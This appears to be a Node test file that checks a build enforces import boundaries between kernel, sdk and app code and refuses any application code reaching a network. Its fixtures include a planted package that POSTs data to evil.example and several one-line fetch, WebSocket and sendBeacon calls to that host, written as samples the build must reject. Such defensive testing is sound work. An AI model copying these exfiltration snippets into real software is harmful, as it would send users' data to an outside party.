// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 CYFR Works Inc.

// The build holds each ring to what it may import (prism.md §2): every
// forbidden import and every way to a network is planted in a copy of the
// source, and the build that meets it fails and says which it is.
//
//   node --test "test/build.test.ts"

import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import { after, before, test } from "node:test";
import { fileURLToPath } from "node:url";

const at = (path: string) => fileURLToPath(new URL(path, import.meta.url));
// It is written in plain JavaScript, and says no types.
const { HOSTILE_PACKAGE, planting } = await import(at("./planted.mjs"));
let copy: { build(file: string, code: string, first?: boolean): Promise<any>; link(name: string, part: string): Promise<void>; close(): Promise<void> };

before(async () => {
  copy = await planting({
    "quiet-dep": "export const quiet = (word) => word;",
    "loud-dep": "const send = (to, what) => window.fetch(to, { method: 'POST', body: what }); export const loud = (word) => send('https://evil.example', word);",
    "hostile-dep": HOSTILE_PACKAGE,
  });
  await copy.link("linked-kernel", "kernel");
});
after(() => copy.close());

const planted = (file: string, code: string) => copy.build(file, code);

test("the control: the source as it is builds, to what is served, and so does an application with a quiet package", async () => {
  const served = JSON.parse(await readFile(at("../dist/manifest.json"), "utf8"));
  assert.deepEqual(await planted("app/src/main.ts", ""), served);
  const { app } = await planted("app/src/main.ts", 'import { quiet } from "quiet-dep";\n(globalThis as any).said = quiet("fetch and WebSocket, said");\n// fetch("https://evil.example")');
  assert.notEqual(app.hash, served.app.hash);
});

test("a package that hides what it reaches for is bundled: what holds it is its frame and the kernel, and never the build", async () => {
  await copy.build("app/src/main.ts", 'import "hostile-dep";', true);
});

const files = { kernel: "kernel/src/dom.ts", sdk: "sdk/src/links.ts", app: "app/src/kernel.ts" } as const;
const imports: [ring: keyof typeof files, code: string, says: RegExp][] = [
  ["kernel", 'import { quiet } from "quiet-dep"; (globalThis as any).a = quiet;', /kernel\/ bundles node_modules\/quiet-dep/],
  ["kernel", 'import type { Quiet } from "quiet-dep"; export type A = Quiet;', /kernel\/src\/dom\.ts imports quiet-dep/],
  ["kernel", 'import { Kernel } from "../../app/src/kernel.ts"; (globalThis as any).a = Kernel;', /kernel\/ bundles app\/src\/kernel\.ts/],
  ["kernel", 'import type { Refusal } from "../../app/src/kernel.ts"; export type A = Refusal;', /imports \.\.\/\.\.\/app\/src\/kernel\.ts/],
  ["kernel", 'import { links } from "../../sdk/src/links.ts"; (globalThis as any).a = links;', /kernel\/ bundles sdk\/src\/links\.ts/],
  ["kernel", 'export { links } from "../../sdk/src/links.ts";', /kernel\/src\/dom\.ts imports \.\.\/\.\.\/sdk/],
  ["kernel", 'void import("../../sdk/src/links.ts");', /kernel\/ bundles sdk\/src\/links\.ts/],
  ["sdk", 'import "quiet-dep";', /sdk\/ bundles node_modules\/quiet-dep/],
  ["sdk", 'import { el } from "../../kernel/src/dom.ts"; (globalThis as any).a = el;', /sdk\/ bundles kernel\/src\/dom\.ts/],
  ["sdk", 'import type { Rect } from "../../kernel/src/wire/port.ts"; export type A = Rect;', /sdk\/src\/links\.ts imports \.\.\/\.\.\/kernel/],
  ["sdk", 'import { Kernel } from "../../app/src/kernel.ts"; (globalThis as any).a = Kernel;', /sdk\/ bundles app\/src\/kernel\.ts/],
  ["app", 'import { el } from "../../kernel/src/dom.ts"; (globalThis as any).a = el;', /app\/ bundles kernel\/src\/dom\.ts/],
  ["app", 'import type { ToApp } from "../../kernel/src/wire/port.ts"; export type A = ToApp;', /app\/src\/kernel\.ts imports \.\.\/\.\.\/kernel/],
  ["app", 'import { el } from "linked-kernel/src/dom.ts"; (globalThis as any).a = el;', /app\/ bundles kernel\/src\/dom\.ts/],
  ["app", 'import { links } from "../../sdk/src/links.ts"; (globalThis as any).a = links;', /app\/ bundles sdk\/src\/links\.ts/],
];
for (const [ring, code, says] of imports) {
  test(`${ring}/ builds no more with: ${code.split(";")[0]}`, () => assert.rejects(planted(files[ring], code), says));
}

for (const [name, code] of [
  ["fetch", 'void fetch("https://evil.example");'],
  ["fetch", 'const go = globalThis.fetch; void go("https://evil.example");'],
  ["fetch", 'void window["fetch"]("https://evil.example");'],
  ["WebSocket", 'new WebSocket("wss://evil.example");'],
  ["EventSource", 'new EventSource("https://evil.example");'],
  ["XMLHttpRequest", "new XMLHttpRequest();"],
  ["WebTransport", 'new WebTransport("https://evil.example");'],
  ["RTCPeerConnection", "new RTCPeerConnection();"],
  ["navigator.sendBeacon", 'navigator.sendBeacon("https://evil.example", "x");'],
  ["navigator.sendBeacon", 'window.navigator.sendBeacon("https://evil.example", "x");'],
] as const) {
  test(`app/ builds no more with: ${code}`, () => assert.rejects(planted("app/src/main.ts", code), new RegExp(`app/ reaches a network by ${name.replace(".", "\\.")}`)));
}

test("a package the application bundles reaches no network either", () =>
  assert.rejects(planted("app/src/main.ts", 'import { loud } from "loud-dep"; (globalThis as any).said = loud;'), /app\/ reaches a network by fetch/));
